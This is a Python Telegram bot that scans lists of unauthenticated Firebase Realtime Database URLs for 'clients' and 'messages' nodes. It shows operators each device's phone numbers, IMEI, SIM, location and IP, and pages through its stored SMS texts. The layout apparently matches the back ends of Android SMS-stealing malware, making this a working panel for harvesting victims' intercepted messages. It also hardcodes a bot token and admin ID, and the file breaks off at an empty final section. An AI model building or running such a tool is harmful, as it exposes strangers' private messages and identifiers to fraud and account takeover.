"""
Firebase Multi-Source Device Monitor Bot — v2
==============================================
• Firebase URLs saved to Render-safe persistent JSON (env-var path)
• All scan results saved to disk (not just memory cache)
• Authorized users list (admin can add by username)
• Online Devices: paginated 5 per page
• Check: total / active / offline count per firebase + globally
• Remove Dead button (0 online) + Remove Duplicates button
• Status renamed to Check
• Restart-safe: fb_sources.json + scan_results.json on /data or cwd
"""

import os, re, json, time, asyncio, logging, traceback
from typing import Any, Dict, List, Optional, Tuple

import aiohttp
from aiohttp import web as _web

from aiogram import Bot, Dispatcher, F, types
from aiogram.enums import ParseMode
from aiogram.client.default import DefaultBotProperties
from aiogram.filters import CommandStart, Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton

# ── CONFIG ────────────────────────────────────────────────────────────────────
BOT_TOKEN: str = os.getenv("BOT_TOKEN", "9064462182:AAE5_8HDX-zKAN_Ne4snzmcZ5EF4AOF4aYk")
ADMIN_ID:  int = int(os.getenv("ADMIN_ID", "8693300983"))

# Render persistent disk mounts at /data — fallback to cwd
_DATA_DIR = "/data" if os.path.isdir("/data") else "."
FB_LIST_FILE    = os.path.join(_DATA_DIR, "fb_sources.json")
SCAN_FILE       = os.path.join(_DATA_DIR, "scan_results.json")
AUTH_FILE       = os.path.join(_DATA_DIR, "auth_users.json")

FB_REQUEST_TIMEOUT = 8
FB_DEEP_SCAN_BYTES = 6 * 1024 * 1024
FB_MSG_BYTES       = 3 * 1024 * 1024
FB_MSG_LIMIT       = 100
FB_RETRY_MAX       = 1
FB_RETRY_BACKOFF   = 1.5
SCAN_CONCURRENCY   = 60

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
log = logging.getLogger(__name__)

bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp  = Dispatcher(storage=MemoryStorage())

# ── FSM ───────────────────────────────────────────────────────────────────────
class S(StatesGroup):
    WAIT_FB_URL  = State()
    WAIT_FB_TXT  = State()
    WAIT_AUTH_UN = State()

# ── DISK HELPERS ──────────────────────────────────────────────────────────────
def _jload(path: str, default):
    try:
        if os.path.exists(path):
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
    except Exception:
        pass
    return default

def _jsave(path: str, data) -> None:
    try:
        os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2)
    except Exception as e:
        log.error(f"_jsave({path}): {e}")

# ── FIREBASE LIST ─────────────────────────────────────────────────────────────
def _fb_load() -> List[Dict]:
    return _jload(FB_LIST_FILE, [])

def _fb_save(data: List[Dict]) -> None:
    _jsave(FB_LIST_FILE, data)

def _fb_add(url: str) -> str:
    """Returns 'added' | 'duplicate' | 'invalid'"""
    norm = _normalize(url)
    if not norm:
        return "invalid"
    data = _fb_load()
    if any(x["url"] == norm for x in data):
        return "duplicate"
    data.append({"url": norm, "added_at": int(time.time())})
    _fb_save(data)
    return "added"

def _fb_remove_idx(idx: int) -> bool:
    data = _fb_load()
    if 0 <= idx < len(data):
        data.pop(idx)
        _fb_save(data)
        return True
    return False

def _fb_remove_urls(urls: List[str]) -> int:
    data = _fb_load()
    before = len(data)
    data = [x for x in data if x["url"] not in urls]
    _fb_save(data)
    return before - len(data)

def _fb_dedup() -> int:
    data = _fb_load()
    seen = set()
    cleaned = []
    for x in data:
        if x["url"] not in seen:
            seen.add(x["url"])
            cleaned.append(x)
    removed = len(data) - len(cleaned)
    _fb_save(cleaned)
    return removed

def _short(url: str) -> str:
    try:
        return url.split("://", 1)[-1].split(".", 1)[0][:22]
    except Exception:
        return url[:22]

def _normalize(url: str) -> Optional[str]:
    try:
        u = url.strip()
        if not u.startswith("http"):
            return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u:
            return None
        u = u.rstrip("/")
        while u.endswith(".json"):
            u = u[:-5].rstrip("/")
        return u
    except Exception:
        return None

# ── AUTH USERS ────────────────────────────────────────────────────────────────
def _auth_load() -> List[Dict]:
    return _jload(AUTH_FILE, [])

def _auth_save(data: List[Dict]) -> None:
    _jsave(AUTH_FILE, data)

def _auth_add(username: str, uid: int = 0) -> bool:
    un = username.lstrip("@").lower()
    data = _auth_load()
    if any(x["username"] == un for x in data):
        return False
    data.append({"username": un, "uid": uid, "added_at": int(time.time())})
    _auth_save(data)
    return True

def _auth_remove(username: str) -> bool:
    un = username.lstrip("@").lower()
    data = _auth_load()
    before = len(data)
    data = [x for x in data if x["username"] != un]
    _auth_save(data)
    return len(data) < before

def _is_authorized(user: types.User) -> bool:
    if user.id == ADMIN_ID:
        return True
    un = (user.username or "").lower()
    data = _auth_load()
    return any(
        x["username"] == un or x.get("uid") == user.id
        for x in data
    )

# ── SCAN RESULTS (disk) ───────────────────────────────────────────────────────
# Structure: {fb_url: {"online": {cid: payload}, "total": N, "offline": N}}
def _scan_load() -> Dict:
    return _jload(SCAN_FILE, {})

def _scan_save(data: Dict) -> None:
    _jsave(SCAN_FILE, data)

# ── FIREBASE HTTP ─────────────────────────────────────────────────────────────
async def _fb_get(session, url, *, max_bytes=FB_DEEP_SCAN_BYTES, retries=FB_RETRY_MAX):
    attempt = 0
    while attempt <= retries:
        attempt += 1
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT)) as r:
                if r.status in (401, 403): return None, "ACCESS_DENIED"
                if r.status == 404:        return None, "NOT_FOUND"
                if r.status >= 400:
                    if attempt <= retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt); continue
                    return None, f"HTTP_{r.status}"
                body = b""
                async for chunk in r.content.iter_chunked(8192):
                    body += chunk
                    if len(body) > max_bytes: return None, "TOO_LARGE"
                text = body.decode("utf-8", errors="ignore").strip()
                if not text or text == "null": return None, "EMPTY"
                return json.loads(text), "OK"
        except asyncio.TimeoutError:
            if attempt <= retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt); continue
            return None, "TIMEOUT"
        except Exception as e:
            if attempt <= retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt); continue
            return None, f"ERR:{e}"
    return None, "RETRIES_EXHAUSTED"

def _ep(base, path="", query=""):
    base = base.rstrip("/")
    p    = path.strip().strip("/")
    url  = f"{base}/.json" if not p else f"{base}/{p}/.json"
    if query: url += f"?{query.lstrip('?')}"
    return url

# ── ONLINE DETECTION ──────────────────────────────────────────────────────────
def _is_online(info: dict) -> bool:
    if not isinstance(info, dict): return False
    st = info.get("status")
    if st is True or st == 1: return True
    if isinstance(st, str) and st.strip().lower() in ("true","online","1","active","yes"): return True
    if info.get("active") is True or info.get("isOnline") is True or info.get("online") is True: return True
    return False

def _device_name(info: dict, cid: str) -> str:
    if not isinstance(info, dict): return cid
    for k in ("modelName","model","deviceName","name","brand"):
        v = info.get(k)
        if v and str(v).strip() not in ("-",""):
            return str(v).strip()
    return cid[:20]

_PHONE_RE = [re.compile(r'\b(?:\+91|91|0)?([6-9]\d{9})\b'), re.compile(r'\b([6-9]\d{9})\b')]

def _phones(info: dict) -> List[str]:
    phones: List[str] = []
    if not isinstance(info, dict): return phones
    fields = [info.get(k) for k in (
        "mobNo","mob_no","mobile","phoneNumber","phone","number",
        "contact","mobileNo","mobileNumber","msisdn","sim1","sim2",
        "sim1Number","sim2Number"
    )]
    for key in ("sim_info","simInfo","sims"):
        node = info.get(key)
        if isinstance(node, (list, dict)):
            items = node if isinstance(node, list) else node.values()
            for item in items:
                if isinstance(item, dict):
                    for k in ("number","phone","mobile","msisdn"):
                        if item.get(k): fields.append(item[k])
    for raw in fields:
        if raw:
            d = re.sub(r"\D","",str(raw))
            if len(d)==12 and d.startswith("91"): d=d[2:]
            elif len(d)==11 and d.startswith("0"): d=d[1:]
            if len(d)==10 and d[0] in "6789" and d not in phones: phones.append(d)
    return phones

def _phones_from_msgs(msgs: Any) -> List[str]:
    found: List[str] = []
    if not isinstance(msgs, dict): return found
    for msg in msgs.values():
        if not isinstance(msg, dict): continue
        text = str(msg.get("body") or msg.get("message") or msg.get("text") or "")
        for pat in _PHONE_RE:
            for m in pat.findall(text):
                d = re.sub(r"\D","",m)
                if len(d)==12 and d.startswith("91"): d=d[2:]
                if len(d)==10 and d[0] in "6789" and d not in found: found.append(d)
    return found

def _meta(info: dict) -> Dict[str,str]:
    if not isinstance(info, dict): return {}
    m = {}
    MAP = {
        "modelName":"Model","model":"Model","brand":"Brand","manufacturer":"Manufacturer",
        "androidVersion":"Android","osVersion":"OS","deviceName":"Device Name",
        "imei":"IMEI","imei1":"IMEI 1","imei2":"IMEI 2","serialNumber":"Serial",
        "battery":"Battery","batteryLevel":"Battery %","latitude":"Lat","longitude":"Lng",
        "ipAddress":"IP","ip":"IP","networkType":"Network","operator":"Operator",
        "carrier":"Carrier","simOperator":"SIM Op","country":"Country",
        "locale":"Locale","timezone":"TZ","lastSeen":"Last Seen","appVersion":"App Ver",
    }
    for k,lbl in MAP.items():
        v = info.get(k)
        if v is not None and str(v).strip() not in ("","-","null","None"):
            if lbl not in m: m[lbl] = str(v).strip()
    return m

# ── SCAN ONE FIREBASE ─────────────────────────────────────────────────────────
async def scan_firebase(fb_url: str) -> Dict:
    """Returns {"online":{cid:payload}, "total":N, "offline":N}"""
    session = aiohttp.ClientSession()
    try:
        root_data, root_status = await _fb_get(session, _ep(fb_url), max_bytes=FB_DEEP_SCAN_BYTES)
        clients_data = None
        messages_node: dict = {}

        if root_status == "OK" and isinstance(root_data, dict):
            clients_data = root_data.get("clients") or root_data.get("devices")
            if not isinstance(clients_data, dict): clients_data = None
            mn = root_data.get("messages")
            messages_node = mn if isinstance(mn, dict) else {}

        if clients_data is None:
            c_data, c_st = await _fb_get(session, _ep(fb_url,"clients"), max_bytes=FB_MSG_BYTES)
            if c_st == "OK" and isinstance(c_data, dict):
                clients_data = c_data
            else:
                return {"online":{}, "total":0, "offline":0}

        if not clients_data:
            return {"online":{}, "total":0, "offline":0}

        total   = len(clients_data)
        online  = [(cid,info) for cid,info in clients_data.items() if isinstance(info,dict) and _is_online(info)]
        offline = total - len(online)

        async def _process(cid: str, info: dict):
            name   = _device_name(info, cid)
            ph     = _phones(info)
            mt     = _meta(info)
            msgs: dict = {}

            m_data = messages_node.get(cid) if messages_node else None
            if not isinstance(m_data, dict):
                q = f'orderBy="$key"&limitToLast={FB_MSG_LIMIT}'
                fetched, _ = await _fb_get(session, _ep(fb_url, f"messages/{cid}", q),
                                           max_bytes=FB_MSG_BYTES, retries=1)
                if isinstance(fetched, dict): m_data = fetched

            if isinstance(m_data, dict) and m_data:
                msgs = m_data
                for p in _phones_from_msgs(m_data):
                    if p not in ph: ph.append(p)

            return cid, {"name":name,"phones":ph,"messages":msgs,"meta":mt}

        sem = asyncio.Semaphore(SCAN_CONCURRENCY)
        async def _bounded(cid, info):
            async with sem:
                return await _process(cid, info)

        results = await asyncio.gather(
            *[asyncio.create_task(_bounded(c,i)) for c,i in online],
            return_exceptions=True
        )

        out = {}
        for r in results:
            if isinstance(r, Exception): continue
            cid, payload = r
            out[cid] = payload

        return {"online": out, "total": total, "offline": offline}

    except Exception as e:
        log.error(f"scan_firebase({fb_url}): {e}")
        return {"online":{}, "total":0, "offline":0}
    finally:
        await session.close()

# ── IN-MEMORY INDEX (rebuilt from disk on startup + after scan) ───────────────
# _dev_index: [(fb_url, cid), ...]
_dev_index: List[Tuple[str,str]] = []
_dead_urls: List[str] = []

def _rebuild_index():
    global _dev_index
    data = _scan_load()
    _dev_index = []
    for fb_url, res in data.items():
        for cid in res.get("online", {}):
            _dev_index.append((fb_url, cid))

def _get_payload(fb_url: str, cid: str) -> Optional[dict]:
    data = _scan_load()
    return data.get(fb_url, {}).get("online", {}).get(cid)

# Load index on startup
_rebuild_index()

# ── UI HELPERS ────────────────────────────────────────────────────────────────
BAR = "━━━━━━━━━━━━━━━━━━━━━━"
DEV_PAGE_SIZE = 5

def _btn(text: str, cb: str) -> InlineKeyboardButton:
    return InlineKeyboardButton(text=text, callback_data=cb)

def kb_home() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📡 Online Devices", "online:0"),  _btn("🔥 Firebases",    "fb_list")],
        [_btn("➕ Add Firebase",   "fb_add"),    _btn("📄 Bulk Add",     "fb_bulk")],
        [_btn("🗑 Remove Dead",    "fb_dead"),   _btn("🔁 Remove Dupes", "fb_dedup")],
        [_btn("👥 Auth Users",     "auth_list"), _btn("✅ Check",        "check")],
    ])

def kb_back() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[[_btn("🏠 Home", "home")]])

def kb_fb_list(data: List[Dict]) -> InlineKeyboardMarkup:
    rows = []
    for i, fb in enumerate(data):
        rows.append([
            _btn(f"🔥 {_short(fb['url'])}", f"fb_detail:{i}"),
            _btn("❌", f"fb_rm:{i}"),
        ])
    rows.append([_btn("🏠 Home", "home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_fb_detail(idx: int) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📡 Scan Now", f"fb_scan:{idx}"), _btn("❌ Remove", f"fb_rm:{idx}")],
        [_btn("🔙 Back", "fb_list"), _btn("🏠 Home", "home")],
    ])

def kb_online(total_devs: int, page: int) -> InlineKeyboardMarkup:
    total_pages = max(1, (total_devs + DEV_PAGE_SIZE - 1) // DEV_PAGE_SIZE)
    rows = []
    start = page * DEV_PAGE_SIZE
    chunk = _dev_index[start: start + DEV_PAGE_SIZE]
    scan_data = _scan_load()

    for i_local, (fb_url, cid) in enumerate(chunk):
        idx = start + i_local
        payload = scan_data.get(fb_url, {}).get("online", {}).get(cid, {})
        name   = payload.get("name", cid[:12])
        phones = payload.get("phones", [])
        ph_str = f"+91{phones[0]}" if phones else "—"
        rows.append([_btn(f"📱 {name}  {ph_str}  [{_short(fb_url)}]", f"dev_view:{idx}")])

    nav = []
    if page > 0:              nav.append(_btn("⬅️ Prev", f"online:{page-1}"))
    nav.append(_btn(f"{page+1}/{total_pages}", "noop"))
    if page < total_pages-1:  nav.append(_btn("Next ➡️", f"online:{page+1}"))
    rows.append(nav)
    rows.append([_btn("🔄 Refresh", "do_scan"), _btn("🏠 Home", "home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_device_detail(dev_idx: int, has_msgs: bool) -> InlineKeyboardMarkup:
    rows = []
    if has_msgs:
        rows.append([_btn("💬 View Messages", f"msg_view:{dev_idx}:0")])
    rows.append([_btn("🔙 Online Devices", "online:0"), _btn("🏠 Home", "home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_msg_pages(dev_idx: int, page: int, total_pages: int) -> InlineKeyboardMarkup:
    nav = []
    if page > 0:             nav.append(_btn("⬅️ Prev", f"msg_view:{dev_idx}:{page-1}"))
    nav.append(_btn(f"{page+1}/{total_pages}", "noop"))
    if page < total_pages-1: nav.append(_btn("Next ➡️", f"msg_view:{dev_idx}:{page+1}"))
    rows = [nav] if nav else []
    rows.append([_btn("🔙 Device", f"dev_view:{dev_idx}"), _btn("🏠 Home", "home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_auth_list(data: List[Dict]) -> InlineKeyboardMarkup:
    rows = []
    for i, u in enumerate(data):
        rows.append([
            _btn(f"@{u['username']}", "noop"),
            _btn("❌", f"auth_rm:{i}"),
        ])
    rows.append([_btn("➕ Add User", "auth_add"), _btn("🏠 Home", "home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

# ── AUTH GUARD ────────────────────────────────────────────────────────────────
async def _deny(c: types.CallbackQuery):
    await c.answer("⛔ Access denied.", show_alert=True)

async def _deny_msg(m: types.Message):
    await m.answer("⛔ Access denied.")

# ── /start + home ─────────────────────────────────────────────────────────────
@dp.message(CommandStart())
async def h_start(m: types.Message, state: FSMContext):
    if not _is_authorized(m.from_user): await _deny_msg(m); return
    await state.clear()
    await m.answer(
        f"<b>🔥 Firebase Device Monitor</b>\n<code>{BAR}</code>\n"
        "Monitor online devices across multiple Firebase sources.",
        reply_markup=kb_home(),
    )

@dp.callback_query(F.data == "home")
async def cb_home(c: types.CallbackQuery, state: FSMContext):
    if not _is_authorized(c.from_user): await _deny(c); return
    await state.clear(); await c.answer()
    await c.message.edit_text(
        f"<b>🔥 Firebase Device Monitor</b>\n<code>{BAR}</code>\n"
        "Monitor online devices across multiple Firebase sources.",
        reply_markup=kb_home(),
    )

@dp.callback_query(F.data == "noop")
async def cb_noop(c: types.CallbackQuery):
    await c.answer()

# ── CHECK (was Status) ────────────────────────────────────────────────────────
@dp.callback_query(F.data == "check")
async def cb_check(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    fbs   = _fb_load()
    scan  = _scan_load()
    total_devices  = sum(r.get("total",0) for r in scan.values())
    total_online   = sum(len(r.get("online",{})) for r in scan.values())
    total_offline  = sum(r.get("offline",0) for r in scan.values())
    auth_count     = len(_auth_load())
    last_scan_fb   = max((r.get("scanned_at",0) for r in scan.values()), default=0)
    last_scan_str  = time.strftime("%d/%m %H:%M", time.localtime(last_scan_fb)) if last_scan_fb else "never"

    lines = [
        f"<b>✅ Check</b>",
        f"<code>{BAR}</code>",
        f"🔥 Firebase sources: <b>{len(fbs)}</b>",
        f"📱 Total devices seen: <b>{total_devices}</b>",
        f"🟢 Online (active): <b>{total_online}</b>",
        f"🔴 Offline: <b>{total_offline}</b>",
        f"👥 Authorized users: <b>{auth_count}</b>",
        f"🕐 Last scan: <b>{last_scan_str}</b>",
    ]
    await c.message.edit_text("\n".join(lines), reply_markup=kb_home())

# ── SCAN ALL ──────────────────────────────────────────────────────────────────
@dp.callback_query(F.data == "do_scan")
async def cb_do_scan(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    fbs = _fb_load()
    if not fbs:
        await c.message.edit_text("No Firebase sources added yet.", reply_markup=kb_home()); return
    await c.message.edit_text(f"⏳ Scanning <b>{len(fbs)}</b> Firebase source(s)…")
    await _run_scan(fbs)
    _rebuild_index()
    total_online = len(_dev_index)
    await c.message.edit_text(
        f"<b>📡 Online Devices — {total_online} active</b>\n"
        f"<code>{BAR}</code>\nTap a device to see full info + messages.",
        reply_markup=kb_online(total_online, 0),
    )

# ── ONLINE DEVICES ────────────────────────────────────────────────────────────
@dp.callback_query(F.data.startswith("online:"))
async def cb_online(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    page = int(c.data.split(":")[1])
    fbs  = _fb_load()
    if not fbs:
        await c.message.edit_text("No Firebase sources added yet.", reply_markup=kb_home()); return

    if not _dev_index:
        # No cached scan — start one
        await c.message.edit_text(f"⏳ Scanning <b>{len(fbs)}</b> Firebase source(s)…")
        await _run_scan(fbs)
        _rebuild_index()

    total = len(_dev_index)
    if not total:
        await c.message.edit_text(
            f"<b>📡 Online Devices</b>\n<code>{BAR}</code>\n"
            f"No online devices found.\nDead Firebases: <b>{len(_dead_urls)}</b>",
            reply_markup=kb_home()
        ); return

    await c.message.edit_text(
        f"<b>📡 Online Devices — {total} active</b>\n"
        f"<code>{BAR}</code>\nTap a device to see full info + messages.",
        reply_markup=kb_online(total, page),
    )

async def _run_scan(fbs: List[Dict]):
    global _dead_urls
    _dead_urls = []
    old_scan = _scan_load()
    tasks = {fb["url"]: asyncio.create_task(scan_firebase(fb["url"])) for fb in fbs}
    done  = await asyncio.gather(*tasks.values(), return_exceptions=True)
    new_scan = {}
    for fb_url, result in zip(tasks.keys(), done):
        if isinstance(result, Exception) or not isinstance(result, dict):
            _dead_urls.append(fb_url)
            # Keep old result if exists
            if fb_url in old_scan:
                new_scan[fb_url] = old_scan[fb_url]
            continue
        result["scanned_at"] = int(time.time())
        new_scan[fb_url] = result
        if not result.get("online"):
            _dead_urls.append(fb_url)
    _scan_save(new_scan)

# ── DEVICE DETAIL ─────────────────────────────────────────────────────────────
@dp.callback_query(F.data.startswith("dev_view:"))
async def cb_dev_view(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    dev_idx = int(c.data.split(":")[1])
    if dev_idx >= len(_dev_index):
        await c.message.edit_text("⚠️ Cache expired. Refresh Online Devices.", reply_markup=kb_home()); return

    fb_url, cid = _dev_index[dev_idx]
    payload = _get_payload(fb_url, cid)
    if not payload:
        await c.message.edit_text("⚠️ Device not found.", reply_markup=kb_home()); return

    name   = payload.get("name", cid)
    ph     = payload.get("phones", [])
    mt     = payload.get("meta", {})
    msgs   = payload.get("messages", {})

    lines = [f"<b>📱 {name}</b>", f"<code>{BAR}</code>",
             f"<b>Firebase:</b> <code>{_short(fb_url)}</code>",
             f"<b>Device ID:</b> <code>{cid}</code>", ""]

    if ph:
        lines.append("<b>📞 Phone Numbers:</b>")
        for p in ph:
            lines.append(f"  • <code>+91 {p[:5]} {p[5:]}</code>")
        lines.append("")

    if mt:
        lines.append("<b>🔧 Device Info:</b>")
        priority = ["Brand","Model","Manufacturer","Android","OS","IMEI","IMEI 1","IMEI 2",
                    "Serial","Battery","Battery %","IP","Network","Operator","Carrier",
                    "SIM Op","Country","Locale","TZ","Lat","Lng","App Ver","Last Seen"]
        shown = set()
        for lbl in priority:
            if lbl in mt:
                lines.append(f"  <b>{lbl}:</b> <code>{mt[lbl]}</code>")
                shown.add(lbl)
        for lbl, val in mt.items():
            if lbl not in shown:
                lines.append(f"  <b>{lbl}:</b> <code>{val}</code>")
        lines.append("")

    mc = len(msgs)
    if mc:
        lines.append(f"<b>💬 Messages:</b> {mc} stored")
        for _, md in sorted(msgs.items(), key=lambda x: x[0], reverse=True)[:2]:
            if isinstance(md, dict):
                body   = str(md.get("body") or md.get("message") or md.get("text") or "")[:100]
                sender = str(md.get("sender") or md.get("from") or "?")
                lines.append(f"  <i>[{sender}]</i> {body}…")
    else:
        lines.append("<b>💬 Messages:</b> none")

    await c.message.edit_text("\n".join(lines),
                              reply_markup=kb_device_detail(dev_idx, bool(msgs)))

# ── MESSAGES VIEW ─────────────────────────────────────────────────────────────
MSG_PAGE = 5

@dp.callback_query(F.data.startswith("msg_view:"))
async def cb_msg_view(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    parts   = c.data.split(":")
    dev_idx = int(parts[1]); page = int(parts[2])

    if dev_idx >= len(_dev_index):
        await c.message.edit_text("⚠️ Cache expired.", reply_markup=kb_home()); return

    fb_url, cid = _dev_index[dev_idx]
    payload = _get_payload(fb_url, cid)
    if not payload:
        await c.message.edit_text("⚠️ Device not found.", reply_markup=kb_home()); return

    name   = payload.get("name", cid)
    ph     = payload.get("phones", [])
    msgs   = payload.get("messages", {})
    ph_str = ", ".join(f"+91{p}" for p in ph) or "—"

    sorted_msgs = sorted(msgs.items(), key=lambda x: x[0], reverse=True)
    total_pages = max(1, (len(sorted_msgs) + MSG_PAGE - 1) // MSG_PAGE)
    page        = max(0, min(page, total_pages - 1))
    chunk       = sorted_msgs[page*MSG_PAGE:(page+1)*MSG_PAGE]

    lines = [f"<b>💬 {name} — Messages</b>", f"<code>{BAR}</code>",
             f"<b>Phones:</b> {ph_str}",
             f"<b>Page {page+1}/{total_pages}</b>  ({len(sorted_msgs)} total)", ""]

    for mid, md in chunk:
        if isinstance(md, dict):
            body   = str(md.get("body") or md.get("message") or md.get("text") or "—")
            sender = str(md.get("sender") or md.get("from") or "?")
            ts_raw = md.get("timestamp") or md.get("time") or mid
            try:    ts = time.strftime("%d/%m %H:%M", time.localtime(int(str(ts_raw)[:10])))
            except: ts = str(ts_raw)[:16]
        else:
            body = str(md); sender = "?"; ts = mid[:16]
        body = body[:300] + ("…" if len(body) > 300 else "")
        lines.append(f"<b>[{sender}]</b>  <i>{ts}</i>\n<code>{body}</code>\n")

    await c.message.edit_text("\n".join(lines),
                              reply_markup=kb_msg_pages(dev_idx, page, total_pages))

# ── FIREBASE LIST ─────────────────────────────────────────────────────────────
@dp.callback_query(F.data == "fb_list")
async def cb_fb_list(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    data = _fb_load()
    if not data:
        await c.message.edit_text("No Firebase sources added yet.", reply_markup=kb_home()); return
    await c.message.edit_text(
        f"<b>🔥 Firebase Sources — {len(data)}</b>\n<code>{BAR}</code>",
        reply_markup=kb_fb_list(data),
    )

@dp.callback_query(F.data.startswith("fb_detail:"))
async def cb_fb_detail(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    idx = int(c.data.split(":")[1]); data = _fb_load()
    if idx >= len(data):
        await c.message.edit_text("Not found.", reply_markup=kb_back()); return
    fb    = data[idx]
    added = time.strftime("%Y-%m-%d", time.localtime(fb.get("added_at",0)))
    scan  = _scan_load().get(fb["url"], {})
    online_c  = len(scan.get("online",{}))
    total_c   = scan.get("total",0)
    offline_c = scan.get("offline",0)
    await c.message.edit_text(
        f"<b>🔥 {_short(fb['url'])}</b>\n<code>{BAR}</code>\n"
        f"<code>{fb['url']}</code>\n"
        f"Added: {added}\n"
        f"🟢 Online: <b>{online_c}</b>  🔴 Offline: <b>{offline_c}</b>  📱 Total: <b>{total_c}</b>",
        reply_markup=kb_fb_detail(idx),
    )

@dp.callback_query(F.data.startswith("fb_rm:"))
async def cb_fb_rm(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    idx = int(c.data.split(":")[1]); data = _fb_load()
    if idx >= len(data):
        await c.message.edit_text("Not found.", reply_markup=kb_back()); return
    name = _short(data[idx]["url"])
    _fb_remove_idx(idx)
    await c.message.edit_text(f"✅ Removed <b>{name}</b>.", reply_markup=kb_home())

@dp.callback_query(F.data.startswith("fb_scan:"))
async def cb_fb_scan(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    idx = int(c.data.split(":")[1]); data = _fb_load()
    if idx >= len(data):
        await c.message.edit_text("Not found.", reply_markup=kb_back()); return
    fb_url = data[idx]["url"]
    await c.message.edit_text(f"⏳ Scanning <b>{_short(fb_url)}</b>…")
    result = await scan_firebase(fb_url)
    result["scanned_at"] = int(time.time())
    scan = _scan_load()
    scan[fb_url] = result
    _scan_save(scan)
    _rebuild_index()
    online_c = len(result.get("online",{}))
    lines = [f"<b>📡 {_short(fb_url)} — {online_c} online</b>", f"<code>{BAR}</code>"]
    for cid, pl in result.get("online",{}).items():
        ph = ", ".join(f"+91{p}" for p in pl["phones"]) or "—"
        lines.append(f"• <b>{pl['name']}</b>  |  {ph}")
    await c.message.edit_text("\n".join(lines), reply_markup=kb_fb_detail(idx))

# ── ADD SINGLE FIREBASE ───────────────────────────────────────────────────────
@dp.callback_query(F.data == "fb_add")
async def cb_fb_add(c: types.CallbackQuery, state: FSMContext):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer(); await state.set_state(S.WAIT_FB_URL)
    await c.message.edit_text(
        "Send the Firebase RTDB URL.\nExample: <code>https://project-default-rtdb.firebaseio.com</code>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","home")]]),
    )

@dp.message(S.WAIT_FB_URL)
async def h_fb_url(m: types.Message, state: FSMContext):
    if not _is_authorized(m.from_user): await _deny_msg(m); return
    url = (m.text or "").strip()
    result = _fb_add(url)
    await state.clear()
    if result == "added":
        await m.answer(f"✅ Added <b>{_short(_normalize(url))}</b>.", reply_markup=kb_home())
    elif result == "duplicate":
        await m.answer(f"⚠️ Already exists.", reply_markup=kb_home())
    else:
        await m.answer("⚠️ Invalid Firebase URL.", reply_markup=kb_home())

# ── BULK ADD ──────────────────────────────────────────────────────────────────
@dp.callback_query(F.data == "fb_bulk")
async def cb_fb_bulk(c: types.CallbackQuery, state: FSMContext):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer(); await state.set_state(S.WAIT_FB_TXT)
    await c.message.edit_text(
        "Upload a <b>.txt file</b> — one Firebase URL per line.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","home")]]),
    )

@dp.message(S.WAIT_FB_TXT)
async def h_fb_txt(m: types.Message, state: FSMContext):
    if not _is_authorized(m.from_user): await _deny_msg(m); return
    if not m.document:
        await m.answer("Please upload a .txt file. Try again or /start to cancel."); return
    await state.clear()
    file = await bot.get_file(m.document.file_id)
    buf  = await bot.download_file(file.file_path)
    lines = buf.read().decode("utf-8", errors="ignore").splitlines()
    added = dup = inv = 0
    for line in lines:
        line = line.strip()
        if not line: continue
        r = _fb_add(line)
        if r == "added":    added += 1
        elif r == "duplicate": dup += 1
        else:               inv  += 1
    await m.answer(
        f"<b>📄 Bulk Import</b>\n<code>{BAR}</code>\n"
        f"✅ Added: <b>{added}</b>\n⏭ Duplicate: <b>{dup}</b>\n❌ Invalid: <b>{inv}</b>",
        reply_markup=kb_home(),
    )

# ── REMOVE DEAD ───────────────────────────────────────────────────────────────
@dp.callback_query(F.data == "fb_dead")
async def cb_fb_dead(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    if not _dead_urls:
        await c.message.edit_text(
            "No dead Firebases tracked.\nRun <b>Online Devices</b> first.",
            reply_markup=kb_home()); return
    removed = _fb_remove_urls(_dead_urls)
    # Also clean from scan results
    scan = _scan_load()
    for u in _dead_urls: scan.pop(u, None)
    _scan_save(scan)
    _dead_urls.clear()
    _rebuild_index()
    await c.message.edit_text(f"🗑 Removed <b>{removed}</b> dead Firebase source(s).", reply_markup=kb_home())

# ── REMOVE DUPLICATES ─────────────────────────────────────────────────────────
